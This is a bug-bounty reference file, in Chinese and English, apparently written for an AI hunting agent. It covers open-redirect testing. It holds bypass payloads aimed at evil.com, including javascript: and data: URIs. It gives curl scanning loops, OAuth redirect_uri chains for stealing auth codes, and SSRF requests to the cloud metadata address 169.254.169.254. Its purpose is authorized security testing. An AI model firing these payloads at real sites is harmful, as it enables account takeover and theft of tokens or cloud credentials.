# hunt-open-redirect · 参考

真实报告源自本仓库第二轮高价值案例（value_score≥8）。`<marker>` 换成你自控的标记域，只跳它证明可控。

## 白名单绕过写法（Bypasses）

设期望域 `target.com`，攻击域 `<marker>`：
```
//<marker>                      /\<marker>                \/\<marker>
https://<marker>                https:/<marker>
https://target.com@<marker>     （@ 前是 userinfo，真正主机是 marker）
https://target.com.<marker>     （后缀绕过：以 target.com 开头的子域）
https://<marker>#target.com     https://<marker>?target.com
https://<marker>\.target.com    https://<marker>%2f%2e%2e
target.com.<marker>             ﹒/／等同形/全角点与斜杠
%2f%2f<marker>  %5c%5c<marker>  \/\/<marker>   （编码/反斜杠）
javascript:...  data:...        （若跳转直接进 href/协议无限制）
```
- 反斜杠/特殊 ASCII 使解析器与校验不一致（#1032610）。
- `#hashfragment` 里带 token 的跳转（#265943）。
- HTTP 走私 / 301 组合（#955170）。
- 头部型：`X-Accel-Redirect` 触发内部重定向（#1027873）。

## 危害升级（价值所在）

- **OAuth token 窃取**：把开放重定向喂进 `redirect_uri`/`response_mode=fragment`，token 随跳转落到 marker（#878779 URL 解码+开放重定向→SSRF；配合 hunt-auth-bypass #1567186）。
- **SSRF 跳板**：服务端跟随重定向 → 开放重定向把内部请求导向内网/元数据（#228377、#894170、#894174，配合 hunt-ssrf）。
- **Referer/token 泄露**：跳转页把敏感 token 放在 URL，Referer 带到 marker（#1327742 referer 跨域泄露 token）。
- **钓鱼**：可信域跳到仿冒页。

## Detection Patterns（怎么判，而非猜）

- **Location 头**：响应 `Location:` 指向 `<marker>`（含各种绕过写法解析后仍是 marker）= 命中。别只看字符串包含 target，要看**最终主机**是不是 marker。
- **前端跳转**：响应体里 `window.location`/`meta refresh`/`<a href>` 指向 marker。
- **跟随后落点**：`curl -I` 不跟随看 Location；或 `curl -L` 看最终 URL 主机。
- **升级验证**：跳转是否携带 token/code（看 marker 侧是否收到）。

## Real Reports（复现索引）

| 手法/升级 | 报告 |
|---|---|
| 反斜杠/特殊 ASCII 绕过 | 1032610 |
| →SSRF（Full read） | 878779 / 228377 |
| →2FA/SSRF 链 | 894170 / 894174 |
| Referer token 泄露 | 1327742 |
| hash fragment token | 265943 |
| X-Accel-Redirect | 1027873 |
| 走私+301 | 955170 |

hunt 顺序：先 `//marker`、`https://target@marker`、后缀 `target.marker` 三板斧 → 命中后看 Location 最终主机 → 评估能否喂 OAuth/SSRF 升级。

## 更多真实案例（第三轮单例补充）

（来自第二轮单例、第三轮语义路由归入本类；仅列此前未收录的报告，作案例索引）

- **协议行为利用**
  - #317931 URL 解析器对 @ 分隔符处理差异绕过同形字攻击防护
  - #678487 Node.js url.parse() Unicode主机名欺骗
  - #378805 ftp 协议绕过 chrome-extension 导航限制
  - #302651 重定向跟随导致凭据泄露
  - #2243710 跨域重定向时 Cookie 未清除（undici-fetch）
  - #384569 Unicode RTL 覆盖字符绕过可信链接警告
  - #1102764 URL 规范化缺失绕过 Slack Blocked Previews
- **开放重定向**
  - #99435 浏览器与服务器URL解析差异绕过OAuth重定向校验
  - #156615 URI解析器空主机名宽容导致开放重定向
  - #946728 Rails 保留参数过滤不完整导致开放重定向和 XSS
  - #1865991 Rails open redirect bypass via URL parsing differences
- **URL验证绕过**
  - #268984 同形异义词攻击绕过 URL 验证
  - #278095 URL 空白字符绕过主机名检测
- **开放重定向绕过**
  - #236599 stristr子串匹配绕过开放重定向保护
- **认证绕过**
  - #1923672 SAML RelayState开放重定向结合OAuth隐式授权窃取令牌
- **OAuth回调绕过**
  - #110293 OAuth回调验证绕过（路径遍历+开放重定向）
- **OAuth重定向窃取**
  - #6017 OAuth redirect_uri 宽松校验结合开放重定向窃取token
- **重定向与认证头**
  - #863979 kubectl 301重定向重放Authorization头
- **URL解析差异**
  - #422279 URL 解析差异导致钓鱼（反斜杠和 @ 符号）
- **OAuth重定向**
  - #26962 OAuth规范错误处理不明确导致开放重定向
- **域名显示欺骗**
  - #563268 Unicode 双向算法绕过域名显示
- **重定向敏感头**
  - #2352957 HTTP 重定向时敏感头未清除
- **协议处理绕过**
  - #369218 浏览器自定义协议处理绕过安全限制
- **域名验证绕过**
  - #1086108 DNS 尾随点绕过域名所有权验证
- **URL解析缺陷**
  - #688048 curl IPv6字面量解析缺陷导致连接意外主机
- **协议绕过**
  - #1819668 RSS源链接打开chrome: URL绕过SOP

<!-- supplementary-reference:start -->

---

## 补充参考资料

> 改编自 [elementalsouls/Claude-BugHunter](https://github.com/elementalsouls/Claude-BugHunter/tree/f2fbee552cee50e7154e843220fed447db42cd98)，按 CC BY 4.0 提供；许可与署名见 `licenses/Claude-BugHunter-CC-BY-4.0.txt` 与 `licenses/Claude-BugHunter-NOTICE.txt`。本节经过标题与引用适配，不表示原作者认可本项目。

### 来源 SKILL.md 正文

## HUNT-OPEN-REDIRECT — Open Redirect

### Crown Jewel Targets

Open redirect alone is Low. Chained to OAuth = Critical (ATO).

**Highest-value chains:**
- **Open redirect → OAuth auth code theft** — redirect_uri contains open redirect on trusted domain → auth code sent to attacker → ATO
- **Open redirect → phishing** — users trust the URL because it starts with target.com
- **Open redirect → SSRF escalation** — if redirect followed server-side → SSRF
- **Open redirect → session fixation** — force user to login endpoint with pre-set session

---

### Attack Surface Signals

```
?redirect=
?next=
?url=
?return=
?returnTo=
?continue=
?dest=
?destination=
?go=
?forward=
?location=
?target=
?redir=
?redirect_uri=
?callback=
?checkout_url=
?success_url=
?cancel_url=
/logout?returnTo=
/login?next=
/sso?callback=
```

---

### Bypass Table

| Technique | Payload |
|-----------|---------|
| Basic | `https://evil.com` |
| Protocol relative | `//evil.com` |
| Backslash bypass | `/\\evil.com` |
| At-sign confusion | `https://target.com@evil.com` |
| Double slash | `//evil.com/%2F..` |
| URL encoding | `%2Fevil.com` |
| Null byte | `evil.com%00target.com` |
| Whitespace | `evil.com%09` or `%20` |
| JavaScript URI | `javascript:window.location='https://evil.com'` |
| Data URI | `data:text/html,<script>window.location='https://evil.com'</script>` |
| Subdomain | `https://target.com.evil.com` |
| Fragment | `https://evil.com#.target.com` |

---

### Step-by-Step Hunting Methodology

#### Phase 1 — Discover Redirect Parameters
```bash
# Extract all redirect candidates from crawl
cat recon/$TARGET/urls.txt | gf redirect > recon/$TARGET/redirect-candidates.txt
wc -l recon/$TARGET/redirect-candidates.txt

# Less common param names
grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout)" \
  recon/$TARGET/urls.txt >> recon/$TARGET/redirect-candidates.txt
```

#### Phase 2 — Basic Test
```bash
COLLAB="https://evil.com"
cat recon/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-redirs 0 "$url")
  [ -n "$LOC" ] && echo "$STATUS | $LOC | $url"
done
```

#### Phase 3 — Bypass Techniques
```bash
BASE_URL="https://$TARGET/redirect?url="
PAYLOADS=(
  "https://evil.com"
  "//evil.com"
  "/\\evil.com"
  "https://$TARGET@evil.com"
  "https://evil.com%23.$TARGET"
  "https://evil.com%09"
)
for P in "${PAYLOADS[@]}"; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
  echo "$P → $LOC"
done
```

#### Phase 3b — DOM-based open redirect (client-side sink)
Server-side `Location:` grepping misses redirects that happen purely in JS. Source (`location.hash`/`location.search`/`document.referrer`) assigned to a navigation sink.
```bash
grep -rEn "location *=|location\.(href|assign|replace)\(|window\.open\(" recon/$TARGET/ --include="*.js" \
  | grep -iE "location\.(hash|search)|URLSearchParams|getParameter|referrer"
# Confirm in a browser (curl can't): open  https://$TARGET/page#https://evil.com  (or ?url=...)
# Common shape:  var u=new URLSearchParams(location.search).get('url'); location=u;
```
(PortSwigger: DOM-based open redirection.)

#### Phase 4 — OAuth Chain Test
```bash
# If target has OAuth, check if redirect_uri accepts open redirect
grep -i "oauth\|authorize\|redirect_uri" recon/$TARGET/urls.txt | head -20

# Construct OAuth URL with open redirect as redirect_uri
# Normal: redirect_uri=https://target.com/callback
# Attack: redirect_uri=https://target.com/redirect?url=https://evil.com
OAUTH_URL="https://$TARGET/oauth/authorize"
curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
```

#### Phase 5 — Server-Side Redirect (SSRF escalation)
```bash
# If the app fetches the redirect target server-side (302 fetch follow)
curl -s "https://$TARGET/proxy?url=https://evil.com/redirect-to-169.254.169.254/latest/meta-data/"

# Or: if app makes HTTP request to the redirect destination
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "Cookie: $SESSION"
```

---

### Automation
```bash
# openredirex
pip3 install openredirex
openredirex -l recon/$TARGET/redirect-candidates.txt -p evil.com

# nuclei
nuclei -u https://$TARGET -t redirect/ -severity medium,high

# gf + qsreplace
cat recon/$TARGET/urls.txt | gf redirect | qsreplace "https://evil.com" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
```

---

### Chain Table

| Open redirect finding | Chain to | Impact |
|----------------------|----------|--------|
| Any open redirect | OAuth redirect_uri bypass | Auth code theft → ATO |
| Any open redirect | Phishing URL with target domain | Social engineering |
| Server-side redirect | SSRF via followed redirect | Internal service access |
| Logout redirect | Session fixation | Force login with known session |

---

### Validation

✅ Location header in response points to evil.com (your controlled domain)
✅ Browser follows redirect to attacker-controlled page

**Severity:**
- Redirect alone: Low (most programs)
- Chains to OAuth code theft → ATO: High/Critical
- Chains to phishing with brand name: Low-Medium
- Server-side → SSRF: High

<!-- supplementary-reference:end -->
